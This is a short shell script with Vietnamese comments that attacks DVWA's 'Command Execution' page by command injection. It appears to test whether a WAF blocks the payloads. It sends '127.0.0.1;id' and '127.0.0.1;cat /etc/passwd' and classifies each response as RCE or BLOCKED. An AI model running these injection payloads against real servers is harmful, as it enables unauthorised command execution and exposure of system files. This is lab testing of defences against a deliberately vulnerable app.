#!/bin/sh
# Kich ban 2 - Thuc thi lenh tu xa (Command Injection) tren trang "Command Execution" cua DVWA.
# O muc low, tham so `ip` duoc ghep thang vao lenh ping. Chen `;id` va `;cat /etc/passwd`
# de chay lenh tren may chu web.
# TAT WAF: ky vong chay duoc lenh.  BAT WAF: ky vong bi chan (403).
. /attack/lib.sh
dvwa_login || { echo "RESULT=login_failed"; exit 0; }

EXEC="$BASE/vulnerabilities/exec/"
run_payload() {
  payload="$1"; desc="$2"
  echo "=== Payload: $desc  ->  ip=$payload"
  body=$(curl -s -b "$COOKIE_JAR" -w "\n[HTTP %{http_code}]" \
         --data-urlencode "ip=$payload" --data "Submit=Submit" "$EXEC")
  echo "$body" | sed 's/<[^>]*>//g' | grep -vE '^\s*$' | tail -15
  echo "----------------------------------------"
  echo "$body"
}

OUT1=$(run_payload "127.0.0.1;id" "chay lenh id")
echo "$OUT1"
OUT2=$(run_payload "127.0.0.1;cat /etc/passwd" "doc /etc/passwd")
echo "$OUT2"

echo "========================================"
# Danh gia rieng tung payload (ho dai, bo sot mot payload van nguy hiem)
r1="?"; echo "$OUT1" | grep -qi "uid=" && r1="RCE" || { echo "$OUT1" | grep -qi "HTTP 403" && r1="BLOCKED"; }
r2="?"; echo "$OUT2" | grep -qi "root:.*:0:0:" && r2="RCE" || { echo "$OUT2" | grep -qi "HTTP 403" && r2="BLOCKED"; }
echo "P1_id=$r1  P2_passwd=$r2"
if [ "$r1" = "RCE" ] && [ "$r2" = "RCE" ]; then
  echo "RESULT=RCE_FULL  (ca hai payload chay duoc)"
elif [ "$r1" = "BLOCKED" ] && [ "$r2" = "BLOCKED" ]; then
  echo "RESULT=BLOCKED  (ca hai payload bi chan)"
else
  echo "RESULT=PARTIAL  (id=$r1, cat/etc/passwd=$r2)"
fi
